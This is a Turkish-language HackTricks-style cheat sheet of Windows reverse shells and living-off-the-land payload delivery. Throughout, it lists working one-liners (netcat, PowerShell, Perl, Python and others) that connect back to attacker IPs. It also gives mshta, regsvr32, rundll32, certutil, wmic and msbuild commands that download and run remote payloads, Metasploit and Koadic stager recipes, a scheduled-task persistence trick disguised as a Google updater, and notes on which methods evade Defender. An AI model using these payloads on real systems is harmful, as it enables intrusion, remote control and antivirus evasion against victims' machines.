# <span class="translation-source-anchor" id="shells---windows"></span>Kabuklar - Windows

{{#include ../../banners/hacktricks-training.md}}

## Lolbas

[lolbas-project.github.io](https://lolbas-project.github.io/) sayfası Windows içindir, Linux için olan [https://gtfobins.github.io/](https://gtfobins.github.io/) sayfası gibi.<sup>[[13]](#references)[[14]](#references)</sup>
Windows, süreç güvenliği için erişim belirteçleri ve ayrıcalıklar kullanır, Windows 11'de ayrıca isteğe bağlı bir `sudo` komutu bulunur.<sup>[[11]](#references)[[12]](#references)</sup> Bazı **ikili dosyaların** **nasıl** beklenmedik eylemler gerçekleştirmek, örneğin **rastgele kod yürütmek** için kötüye kullanılabileceğini bilmek faydalıdır.<sup>[[13]](#references)</sup>

Aşağıda derlenen temel Windows ters kabuk yükleri, HighOn.Coffee ve PayloadsAllTheThings hile sayfalarında da belgelenmiştir; hedefe uygun yolları ve yüklü yorumlayıcıları kullanın.<sup>[[1]](#references)[[4]](#references)</sup>

## NC

```bash
nc.exe -e cmd.exe <Attacker_IP> <PORT>
```

## NCAT

kurban

```
ncat.exe <Attacker_IP> <PORT>  -e "cmd.exe /c (cmd.exe  2>&1)"
#Encryption to bypass firewall
ncat.exe <Attacker_IP> <PORT eg.443> --ssl -e "cmd.exe /c (cmd.exe  2>&1)"
```

saldırgan

```
ncat -l <PORT>
#Encryption to bypass firewall
ncat -l <PORT eg.443> --ssl
```

## SBD

**[sbd](https://www.kali.org/tools/sbd/), taşınabilir ve güvenli bir Netcat alternatifidir**. Unix benzeri sistemlerde ve Win32'de çalışır. Güçlü şifreleme, program yürütme, özelleştirilebilir kaynak bağlantı noktaları ve sürekli yeniden bağlanma gibi özellikleriyle sbd, TCP/IP iletişimi için çok yönlü bir çözüm sunar. Windows kullanıcıları için Kali Linux dağıtımındaki sbd.exe sürümü, Netcat'in güvenilir bir alternatifi olarak kullanılabilir.<sup>[[15]](#references)</sup>

```bash
# Victims machine
sbd -l -p 4444 -e bash -v -n
listening on port 4444


# Atackers
sbd 10.10.10.10 4444
id
uid=0(root) gid=0(root) groups=0(root)
```

## Python

```bash
#Windows
C:\Python27\python.exe -c "(lambda __y, __g, __contextlib: [[[[[[[(s.connect(('10.11.0.37', 4444)), [[[(s2p_thread.start(), [[(p2s_thread.start(), (lambda __out: (lambda __ctx: [__ctx.__enter__(), __ctx.__exit__(None, None, None), __out[0](lambda: None)][2])(__contextlib.nested(type('except', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: __exctype is not None and (issubclass(__exctype, KeyboardInterrupt) and [True for __out[0] in [((s.close(), lambda after: after())[1])]][0])})(), type('try', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: [False for __out[0] in [((p.wait(), (lambda __after: __after()))[1])]][0]})())))([None]))[1] for p2s_thread.daemon in [(True)]][0] for __g['p2s_thread'] in [(threading.Thread(target=p2s, args=[s, p]))]][0])[1] for s2p_thread.daemon in [(True)]][0] for __g['s2p_thread'] in [(threading.Thread(target=s2p, args=[s, p]))]][0] for __g['p'] in [(subprocess.Popen(['\\windows\\system32\\cmd.exe'], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE))]][0])[1] for __g['s'] in [(socket.socket(socket.AF_INET, socket.SOCK_STREAM))]][0] for __g['p2s'], p2s.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: (__l['s'].send(__l['p'].stdout.read(1)), __this())[1] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 'p2s')]][0] for __g['s2p'], s2p.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: [(lambda __after: (__l['p'].stdin.write(__l['data']), __after())[1] if (len(__l['data']) > 0) else __after())(lambda: __this()) for __l['data'] in [(__l['s'].recv(1024))]][0] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 's2p')]][0] for __g['os'] in [(__import__('os', __g, __g))]][0] for __g['socket'] in [(__import__('socket', __g, __g))]][0] for __g['subprocess'] in [(__import__('subprocess', __g, __g))]][0] for __g['threading'] in [(__import__('threading', __g, __g))]][0])((lambda f: (lambda x: x(x))(lambda y: f(lambda: y(y)()))), globals(), __import__('contextlib'))"
```

## Perl

```bash
perl -e 'use Socket;$i="ATTACKING-IP";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"ATTACKING-IP:80");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
#Windows
ruby -rsocket -e 'c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## Lua

```bash
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## OpenSSH

Saldırgan (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port> #Here you will be able to introduce the commands
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port2> #Here yo will be able to get the response
```

Kurban

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## PowerShell

```bash
powershell -exec bypass -c "(New-Object Net.WebClient).Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;iwr('http://10.2.0.5/shell.ps1')|iex"
powershell "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.9:8000/ipw.ps1')"
Start-Process -NoNewWindow powershell "IEX(New-Object Net.WebClient).downloadString('http://10.222.0.26:8000/ipst.ps1')"
echo IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.13:8000/PowerUp.ps1') | powershell -noprofile
```

Ağ çağrısını gerçekleştiren süreç: **powershell.exe**\
Diske yazılan yük: **HAYIR** (_en azından procmon kullanarak bulabildiğim bir yerde değil !_).<sup>[[5]](#references)</sup>

```bash
powershell -exec bypass -f \\webdavserver\folder\payload.ps1
```

Ağ çağrısı yapan işlem: **svchost.exe**\
Diske yazılan yük: **WebDAV istemcisi yerel önbelleği**.<sup>[[5]](#references)</sup>

**Tek satır:**

```bash
$client = New-Object System.Net.Sockets.TCPClient("10.10.10.10",80);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

**Bu belgenin sonunda farklı PowerShell kabukları hakkında daha fazla bilgi edinin**

## Mshta

- [Buradan](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
mshta vbscript:Close(Execute("GetObject(""script:http://webserver/payload.sct"")"))
```

```bash
mshta http://webserver/payload.hta
```

```bash
mshta \\webdavserver\folder\payload.hta
```

#### <span class="translation-source-anchor" id="example-of-hta-psh-reverse-shell-use-hta-to-download-and-execute-ps-backdoor"></span>**hta-psh ters kabuk örneği (PS arka kapısını indirip çalıştırmak için hta kullanın)**

```xml
 <scRipt language="VBscRipT">CreateObject("WscrIpt.SheLL").Run "powershell -ep bypass -w hidden IEX (New-ObjEct System.Net.Webclient).DownloadString('http://119.91.129.12:8080/1.ps1')"</scRipt>
```

**hta hazırlayıcısını kullanarak bir Koadic zombi dosyasını çok kolay bir şekilde indirip çalıştırabilirsiniz**.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="hta-example"></span>hta örneği

[**Burada**](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f).<sup>[[7]](#references)</sup>

```xml
<html>
<head>
<HTA:APPLICATION ID="HelloExample">
<script language="jscript">
        var c = "cmd.exe /c calc.exe";
        new ActiveXObject('WScript.Shell').Run(c);
</script>
</head>
<body>
<script>self.close();</script>
</body>
</html>
```

#### **mshta - sct**

[**Burada**](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17).<sup>[[8]](#references)</sup>

```xml
<?XML version="1.0"?>
<!-- rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";o=GetObject("script:http://webserver/scriplet.sct");window.close();  -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:http://webserver/scriplet.sct"")")) -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:C:\local\path\scriptlet.sct"")")) -->
<scriptlet>
<public>
</public>
<script language="JScript">
<![CDATA[
    var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
]]>
</script>
</scriptlet>
```

#### **Mshta - Metasploit**

```bash
use exploit/windows/misc/hta_server
msf exploit(windows/misc/hta_server) > set srvhost 192.168.1.109
msf exploit(windows/misc/hta_server) > set lhost 192.168.1.109
msf exploit(windows/misc/hta_server) > exploit
```

```bash
Victim> mshta.exe //192.168.1.109:8080/5EEiDSd70ET0k.hta #The file name is given in the output of metasploit
```

**Defender tarafından algılandı**

## **Rundll32**

[**DLL merhaba dünya örneği**](https://github.com/carterjones/hello-world-dll)

- [Buradan](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
rundll32 \\webdavserver\folder\payload.dll,entrypoint
```

```bash
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication";o=GetObject("script:http://webserver/payload.sct");window.close();
```

**Defender tarafından algılandı**

**Rundll32 - sct**

[mshta - sct](#mshta-sct) bölümünde gösterilen scriptlet'i yeniden kullanın; başındaki açıklama, ilgili `rundll32.exe` başlatıcısını içerir.<sup>[[8]](#references)</sup>

#### **Rundll32 - Metasploit**

```bash
use windows/smb/smb_delivery
run
#You will be given the command to run in the victim: rundll32.exe \\10.2.0.5\Iwvc\test.dll,0
```

**Rundll32 - Koadic**

```bash
use stager/js/rundll32_js
set SRVHOST 192.168.1.107
set ENDPOINT sales
run
#Koadic will tell you what you need to execute inside the victim, it will be something like:
rundll32.exe javascript:"\..\mshtml, RunHTMLApplication ";x=new%20ActiveXObject("Msxml2.ServerXMLHTTP.6.0");x.open("GET","http://10.2.0.5:9997/ownmG",false);x.send();eval(x.responseText);window.close();
```

## Regsvr32

- [Buradan](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
regsvr32 /u /n /s /i:http://webserver/payload.sct scrobj.dll
```

```
regsvr32 /u /n /s /i:\\webdavserver\folder\payload.sct scrobj.dll
```

**Defender tarafından algılandı**

#### <span class="translation-source-anchor" id="regsvr32--arbitrary-dll-export-with-i-argument-gatekeeping--persistence"></span>Regsvr32 – /i bağımsız değişkeniyle rastgele DLL dışa aktarımı (denetim ve kalıcılık)

Uzak betik parçacıklarını (`scrobj.dll`) yüklemenin yanı sıra `regsvr32.exe`, yerel bir DLL yükleyip `DllRegisterServer`/`DllUnregisterServer` dışa aktarımlarını çağırır. Özel yükleyiciler, imzalı bir LOLBin ile aynı görünürken keyfî kod yürütmek için bunu sık sık kötüye kullanır. Gerçek saldırılarda görülen iki taktik notu:<sup>[[6]](#references)</sup>

- Kontrol argümanı: Belirli bir anahtar `/i:<arg>` üzerinden iletilmezse DLL kapanır; örneğin Chromium işleyici alt süreçlerini taklit etmek için `/i:--type=renderer`. Bu, yanlışlıkla yürütülme olasılığını azaltır ve sanal alanları zor durumda bırakır.
- Kalıcılık: `regsvr32`'yi DLL'yi sessizce, yüksek ayrıcalıklarla ve gereken `/i` argümanıyla çalıştıracak şekilde zamanlayıp bir güncelleme görevi gibi gösterin:
  ```powershell
  Register-ScheduledTask \
    -Action (New-ScheduledTaskAction -Execute "regsvr32" -Argument "/s /i:--type=renderer \"%APPDATA%\Microsoft\SystemCertificates\<name>.dll\"") \
    -Trigger (New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 1)) \
    -TaskName 'GoogleUpdaterTaskSystem196.6.2928.90.{FD10B0DF-...}' \
    -TaskPath '\\GoogleSystem\\GoogleUpdater' \
    -Settings (New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -ExecutionTimeLimit 0 -DontStopOnIdleEnd) \
    -RunLevel Highest
  ```

Ayrıca bkz.: JS yükleyici hazırlayan ve daha sonra `regsvr32` ile kalıcılık sağlayan ClickFix pano-PowerShell çeşidi.<sup>[[6]](#references)</sup>
{{#ref}}
../../generic-methodologies-and-resources/phishing-methodology/clipboard-hijacking.md
{{#endref}}


[**Buradan**](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1).<sup>[[9]](#references)</sup>

```html
<?XML version="1.0"?>
<!-- regsvr32 /u /n /s /i:http://webserver/regsvr32.sct scrobj.dll -->
<!-- regsvr32 /u /n /s /i:\\webdavserver\folder\regsvr32.sct scrobj.dll -->
<scriptlet>
<registration
    progid="PoC"
    classid="{10001111-0000-0000-0000-0000FEEDACDC}" >
    <script language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
        ]]>
</script>
</registration>
</scriptlet>
```

#### **Regsvr32 - Metasploit**

```bash
use multi/script/web_delivery
set target 3
set payload windows/meterpreter/reverse/tcp
set lhost 10.2.0.5
run
#You will be given the command to run in the victim: regsvr32 /s /n /u /i:http://10.2.0.5:8080/82j8mC8JBblt.sct scrobj.dll
```

**regsvr aşamasını kullanarak bir Koadic zombisini çok kolayca indirip çalıştırabilirsiniz**.<sup>[[3]](#references)</sup>

## Certutil

- [Buradan](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

Bir B64dll indirin, kodunu çözün ve çalıştırın.<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.dll & C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil /logfile= /LogToConsole=false /u payload.dll
```

Bir B64exe indirin, kodunu çözün ve çalıştırın.<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.exe & payload.exe
```

**Defender tarafından algılandı**

## **Cscript/Wscript**

```bash
powershell.exe -c "(New-Object System.NET.WebClient).DownloadFile('http://10.2.0.5:8000/reverse_shell.vbs',\"$env:temp\test.vbs\");Start-Process %windir%\system32\cscript.exe \"$env:temp\test.vbs\""
```

**Cscript - Metasploit**

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 -f vbs > shell.vbs
```

**Defender tarafından algılandı**

## PS-Bat

```bash
\\webdavserver\folder\batchfile.bat
```

Ağ çağrısı yapan işlem: **svchost.exe**\
Diske yazılan yük: **WebDAV istemcisi yerel önbelleği**.<sup>[[5]](#references)</sup>

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 > shell.bat
impacket-smbserver -smb2support kali `pwd`
```

```bash
\\10.8.0.3\kali\shell.bat
```

**Defender tarafından algılandı**

## **MSIExec**

Saldırgan

```
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.2.0.5 lport=1234 -f msi > shell.msi
python -m SimpleHTTPServer 80
```

Victim:

```
victim> msiexec /quiet /i \\10.2.0.5\kali\shell.msi
```

**Algılandı**

## **Wmic**

- [Buradan](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
wmic os get /format:"https://webserver/payload.xsl"
```

Örnek xsl dosyası [buradan](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7).<sup>[[10]](#references)</sup>

```xml
<?xml version='1.0'?>
<stylesheet xmlns="http://www.w3.org/1999/XSL/Transform" xmlns:ms="urn:schemas-microsoft-com:xslt" xmlns:user="placeholder" version="1.0">
<output method="text"/>
    <ms:script implements-prefix="user" language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("cmd.exe /c echo IEX(New-Object Net.WebClient).DownloadString('http://10.2.0.5/shell.ps1') | powershell -noprofile -");
        ]]>
    </ms:script>
</stylesheet>
```

**Algılanmadı**

**wmic stager'ını kullanarak bir Koadic zombie'yi çok kolayca indirip çalıştırabilirsiniz**.<sup>[[3]](#references)</sup>

## Msbuild

- [Buradan](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```
cmd /V /c "set MB="C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe" & !MB! /noautoresponse /preprocess \\webdavserver\folder\payload.xml > payload.xml & !MB! payload.xml"
```

Bu proje, MSBuildShell'i uygulama beyaz listelemesini ve `powershell.exe` kısıtlamalarını aşabilen ve PowerShell benzeri bir kabuk sağlayan bir PowerShell barındırıcısı olarak belgeler.<sup>[[16]](#references)</sup>\
Bunu indirip çalıştırmanız yeterli: [https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj](https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj).<sup>[[16]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe MSBuildShell.csproj
```

**Algılanmadı**

Kötü amaçlı bir C# projesi, herhangi biri açıkça `MSBuild.exe`'yi çağırmadan veya projeyi derlemeden önce, Visual Studio'da açıldığında bir [MSBuild tasarım zamanı hedefini çalıştırabilir](../../desktop-application-security/visual-studio-project-msbuild-execution.md).<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="precompiled-net-tasks"></span>Önceden derlenmiş .NET görevleri

Projeye satır içi C# eklemek yerine, **önceden derlenmiş bir görev DLL'sini** `UsingTask` ile kaydedin.<sup>[[29]](#references)</sup> Başvurulan sınıfın `Microsoft.Build.Framework.ITask` uygulaması gerekir; bunun yaygın bir yolu, `Microsoft.Build.Utilities.Task` sınıfından türetmek ve `Execute()` metodunu geçersiz kılmaktır. Herhangi bir .NET DLL'si yeterli değildir.<sup>[[30]](#references)</sup>

Netskope, kullanıcı tarafından yazılabilir bir dizinde yeniden adlandırılmış, Microsoft imzalı bir .NET Framework MSBuild yürütülebilir dosyası (`NovosUpdater.exe`) ve görev DLL'siyle birlikte aşağıdaki proje dosyasını (`NovosUpdater.csproj`) belgeledi. Hedef, satır içi bir `CodeTaskFactory` gövdesi olmadan DLL destekli görevi çağırır.<sup>[[31]](#references)</sup>

```xml
<?xml version="1.0" encoding="utf-8"?>
<Project DefaultTargets="Default" ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <UsingTask TaskName="PhoneNumbers.Internal.DelegatingHandler" AssemblyFile="PhoneNumbers.dll" Runtime="CLR4" Architecture="*" />
  <Target Name="Default">
    <DelegatingHandler />
  </Target>
</Project>
```

Belgelenen çağrı, yeniden adlandırılmış MSBuild yürütülebilir dosyasını kullanır:<sup>[[31]](#references)</sup>

```cmd
NovosUpdater.exe /nologo NovosUpdater.csproj /nodereuse:false
```

**Derleme yükleme:** göreli bir `AssemblyFile`, `UsingTask` bildirimini içeren proje veya targets dosyasının dizinine göre çözümlenir; **kabuk tarafından kullanılan geçerli dizine göre değil**. Yalnızca kaydetmek, derlemeyi yüklemez. MSBuild, görevi ilk kez kullandığında derlemeyi yükler.<sup>[[29]](#references)</sup>

**Çalışma zamanı ve mimari:** `Runtime="CLR4"`, .NET Framework MSBuild gerektirir. `dotnet build` tarafından kullanılan .NET MSBuild sürümü, `CLR4` görevlerini çalıştıramaz. Çalışan altyapı istenen çalışma zamanı veya mimariyi karşılamıyorsa MSBuild, görevi işlem içinde çalıştırmak yerine ayrı bir görev ana bilgisayarı süreci kullanabilir.<sup>[[29]](#references)</sup>

## **CSC**

Kurbanın makinesinde C# kodu derleyin.<sup>[[17]](#references)[[18]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /unsafe /out:shell.exe shell.cs
```

Temel bir C# ters kabuğunu buradan indirebilirsiniz: [https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc](https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc)

**Algılanmadı**

## **Regasm/Regsvc**

- [Buradan](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe /u \\webdavserver\folder\payload.dll
```

**Denemedim**

[**https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182**](https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182).<sup>[[2]](#references)</sup>

## Odbcconf

- [Buradan](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
odbcconf /s /a {regsvr \\webdavserver\folder\payload_dll.txt}
```

**Denemedim**

[**https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2**](https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="powershell-shells"></span>PowerShell Kabukları

### PS-Nishang

[https://github.com/samratashok/nishang](https://github.com/samratashok/nishang)

**Kabuklar** klasöründe birçok farklı kabuk bulunur. Invoke-_PowerShellTcp.ps1_ 'yi indirip çalıştırmak için betiğin bir kopyasını oluşturun ve dosyanın sonuna şunu ekleyin:<sup>[[19]](#references)</sup>

```
Invoke-PowerShellTcp -Reverse -IPAddress 10.2.0.5 -Port 4444
```

Betiği bir web sunucusunda yayımlayın ve kurban tarafında çalıştırın:<sup>[[19]](#references)[[20]](#references)[[21]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.11.0.134/shell2.ps1')|iex"
```

Defender bunu (henüz, 04.03.2019 itibarıyla) kötü amaçlı kod olarak algılamıyor.

**YAPILACAK: Diğer Nishang kabuklarını kontrol et**

### **PS-Powercat**

[**https://github.com/besimorhino/powercat**](https://github.com/besimorhino/powercat)

İndirin, bir web sunucusu başlatın, dinleyiciyi başlatın ve kurbanın tarafında çalıştırın:<sup>[[22]](#references)</sup>

```
 powershell -exec bypass -c "iwr('http://10.2.0.5/powercat.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

Defender bunu (henüz, 04.03.2019 itibarıyla) kötü amaçlı kod olarak algılamıyor.

**powercat'in sunduğu diğer seçenekler:**

Bağlı kabuklar, ters kabuk (TCP, UDP, DNS), bağlantı noktası yönlendirme, yükleme/indirme, yük oluşturma, dosya sunma...<sup>[[22]](#references)</sup>

```
Serve a cmd Shell:
    powercat -l -p 443 -e cmd
Send a cmd Shell:
    powercat -c 10.1.1.1 -p 443 -e cmd
Send a powershell:
    powercat -c 10.1.1.1 -p 443 -ep
Send a powershell UDP:
    powercat -c 10.1.1.1 -p 443 -ep -u
TCP Listener to TCP Client Relay:
    powercat -l -p 8000 -r tcp:10.1.1.16:443
Generate a reverse tcp payload which connects back to 10.1.1.15 port 443:
    powercat -c 10.1.1.15 -p 443 -e cmd -g
Start A Persistent Server That Serves a File:
    powercat -l -p 443 -i C:\inputfile -rep
```

### Empire

[https://github.com/EmpireProject/Empire](https://github.com/EmpireProject/Empire)

Bir PowerShell başlatıcısı oluşturun, bir dosyaya kaydedin, ardından indirip çalıştırın.<sup>[[23]](#references)[[26]](#references)[[27]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/launcher.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

**Kötü amaçlı kod olarak algılandı**

### MSF-Unicorn

[https://github.com/trustedsec/unicorn](https://github.com/trustedsec/unicorn)

Unicorn kullanarak Metasploit arka kapısının bir PowerShell sürümünü oluşturun.<sup>[[24]](#references)</sup>

```
python unicorn.py windows/meterpreter/reverse_https 10.2.0.5 443
```

Oluşturulan kaynakla msfconsole'u başlatın:<sup>[[24]](#references)</sup>

```
msfconsole -r unicorn.rc
```

_powershell_attack.txt_ dosyasını sunan bir web sunucusu başlatın ve dosyayı kurbanın bilgisayarında çalıştırın:<sup>[[24]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/powershell_attack.txt')|iex"
```

**Kötü amaçlı kod olarak algılandı**

## <span class="translation-source-anchor" id="more"></span>Daha fazla

[PS>Attack](https://github.com/jaredhaight/PSAttack) Önceden yüklenmiş bazı saldırı amaçlı PS modüllerini içeren PS konsolu (şifrelenmiş)\
[https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f9](https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f93c)[\
WinPWN](https://github.com/SecureThisShit/WinPwn) Bazı saldırı amaçlı PS modüllerini ve proxy algılamayı (IEX) içeren PS konsolu.<sup>[[25]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Ters Kabuk Kopya Kağıdı: PHP, ASP, Netcat, Bash ve Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [Arno0x'in GitHub Gist'leri](https://gist.github.com/Arno0x)
- [3] [Koadic – COM Komuta ve Kontrol Çerçevesi](https://www.hackingarticles.in/koadic-com-command-control-framework/)
- [4] [Ters Kabuk Kopya Kağıdı - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [Uzak Yükü İndirip İstediğiniz Kodu Çalıştırmak için Windows Tek Satır Komutları](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)
- [6] [Check Point Research – Pure Curtain'ın Ardında: RAT'ten Derleyiciye, Kodlayıcıya](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [7] [calc.hta – HTA tersine yürütme örneği (Arno0x gist'i)](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f)
- [8] [scriptlet.sct – mshta/rundll32 scriptlet örneği (Arno0x gist'i)](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17)
- [9] [regsvr32.sct – Regsvr32 scriptlet örneği (Arno0x gist'i)](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1)
- [10] [wmic.xsl – WMIC XSL stil sayfası örneği (Arno0x gist'i)](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7)
- [11] [Erişim Belirteçleri – Win32 uygulamaları (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/secauthz/access-tokens)
- [12] [Windows için Sudo (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/advanced-settings/sudo/)
- [13] [LOLBAS](https://lolbas-project.github.io/)
- [14] [GTFOBins](https://gtfobins.github.io/)
- [15] [sbd | Kali Linux Araçları](https://www.kali.org/tools/sbd/)
- [16] [MSBuildShell](https://github.com/Cn33liz/MSBuildShell)
- [17] [Derleyici Seçenekleri – dil özelliği kuralları (Microsoft Learn)](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/language)
- [18] [Derleyici Seçenekleri – çıktı seçenekleri (Microsoft Learn)](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/output)
- [19] [Nishang](https://github.com/samratashok/nishang)
- [20] [Web İsteğini Çağır (Microsoft Learn)](https://learn.microsoft.com/en-us/powershell/module/Microsoft.PowerShell.Utility/Invoke-WebRequest?view=powershell-5.1)
- [21] [İfadeyi Çalıştır (Microsoft Learn)](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-expression?view=powershell-7.5)
- [22] [powercat](https://github.com/besimorhino/powercat)
- [23] [Empire (arşivlenmiş depo)](https://github.com/EmpireProject/Empire)
- [24] [Unicorn](https://github.com/trustedsec/unicorn)
- [25] [WinPwn](https://github.com/SecureThisShit/WinPwn)
- [26] [Empire Wiki](https://bc-security.gitbook.io/empire-wiki/)
- [27] [Çoklu oluşturma aracısı | İmparatorluk Vikisi](https://bc-security.gitbook.io/empire-wiki/stagers/multi_generate_agent)
- [28] [Unit 42 - Blinder Tünel Kampanyası Irak Altyapısını Hedef Alıyor](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [29] [Microsoft Learn - UsingTask öğesi (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/usingtask-element-msbuild?view=visualstudio)
- [30] [Microsoft Learn - MSBuild için görev yazma](https://learn.microsoft.com/en-us/visualstudio/msbuild/task-writing?view=visualstudio)
- [31] [Netskope Threat Labs - PavinLoader'ın Yeni Zincirinin İçinde](https://threatlabs.netskope.com/blog/2026/11/inside-pavinloader)

